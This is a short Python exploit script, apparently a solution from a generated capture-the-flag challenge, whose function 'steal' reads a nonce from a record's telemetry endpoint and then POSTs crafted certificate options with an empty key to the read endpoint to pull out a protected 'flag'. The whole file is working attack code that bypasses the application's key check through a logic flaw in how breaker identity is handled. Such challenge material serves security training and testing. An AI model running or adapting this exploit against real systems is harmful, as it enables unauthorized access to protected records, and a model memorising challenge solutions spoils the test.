#!/usr/bin/env python3
"""Generation 14 path 4: time sorting discards breaker identity."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    offset = nonce % 9
    options = {"role": "selectivity-certificate", "challenge": nonce % 97,
               "breaker_ids": [1, 7], "trip_ms": [40 + offset, 70 + offset]}
    request = urllib.request.Request(
        f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
